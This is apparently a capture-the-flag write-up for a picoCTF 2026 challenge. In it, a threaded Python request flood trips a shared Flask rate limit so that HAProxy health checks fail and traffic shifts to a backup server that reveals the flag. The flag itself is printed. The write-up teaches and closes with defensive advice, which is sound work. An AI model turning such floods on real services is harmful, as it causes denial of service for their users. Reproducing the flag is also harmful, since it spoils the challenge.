# Failure Failure

## Overview

This is a **General Skills** challenge from **picoCTF 2026**, made by **Darkraicg492**.

A load balancer (HAProxy) sits in front of two web servers:

- `s1` is the main server.
- `s2` is a backup server.

Only the backup prints the flag. HAProxy uses `s2` only when `s1` fails its health check. Your job is to make `s1` unhealthy.

## Goal

Understand health checks and force a failover to the backup server.

## Tools Used

| Tool | What it does |
| --- | --- |
| A browser | Launches the instance. |
| `curl` / `python` | Sends many requests and reads the responses. |

## Important Concepts

- **High availability (HA):** if one server fails, another takes over.
- **Health check:** HAProxy sends `GET /` to each server every 2 seconds. A non-200 answer counts as a failure.
- **`fall 2` / `rise 3`:** after 2 failed checks the server is marked DOWN; after 3 good checks it is back UP.
- **Backup server:** `s2` is used only when `s1` is DOWN.
- **Rate limit:** the Flask app allows 300 requests per minute (for everyone) and answers 503 above that.

The config:

```text
backend servers
    option httpchk GET /
    http-check expect status 200
    server s1 *:8000 check inter 2s fall 2 rise 3
    server s2 *:9000 check backup inter 2s fall 2 rise 3
```

The app:

```python
@app.errorhandler(429)
def ratelimit_exceeded(e):
    return "Service Unavailable: Rate limit exceeded", 503

@app.route('/')
def home():
    if os.getenv("IS_BACKUP") == "yes":
        flag = os.getenv("FLAG")
    else:
        flag = "No flag in this service"
    return render_template("index.html", flag=flag)
```

## Step-by-Step Explanation

![The Failure Failure challenge page](images/challenge-overview.png)

### Step 1: Open the app

The page links the running application, the HAProxy config, and the app code. Read both files first.

### Step 2: Notice the link between the rate limit and the health check

- Your requests go to `s1`.
- After 300 requests in one minute, `s1` answers 503.
- The HAProxy health check also gets 503.
- Two failed checks (about 4 seconds) mark `s1` DOWN.
- Then traffic goes to `s2`, which has the flag.

### Step 3: Send a burst of requests

```python
import urllib.request
from concurrent.futures import ThreadPoolExecutor

base = "http://chatelaine.cylabacademy.net:<port>"

def get(_):
    try:
        with urllib.request.urlopen(base + "/", timeout=4) as response:
            return response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.read().decode("utf-8", "replace")

with ThreadPoolExecutor(max_workers=24) as pool:
    for body in pool.map(get, range(900)):
        if "academy{" in body:
            print(body)
            break
```

Use many threads so the 300 requests arrive in a short time.

### Step 4: Read the flag

One of the responses comes from the backup server and contains:

```text
academy{f41l0v3r_f0r_7h3_w1n_ff05bda3}
```

After the burst, both servers may be rate-limited for a moment (503 from HAProxy). That is normal. The flag is already captured.

## Result

```text
academy{f41l0v3r_f0r_7h3_w1n_ff05bda3}
```

## What We Learned

- A health check is just a request with an expected status code.
- A shared rate limit can make a healthy server look dead.
- Backup servers often have less protection and extra data.
- Reading config and source first saves a lot of guessing.

## Defensive Note

Health-check endpoints should be separate from user endpoints, and should not share a global rate limit. Monitor flapping and sudden failovers.
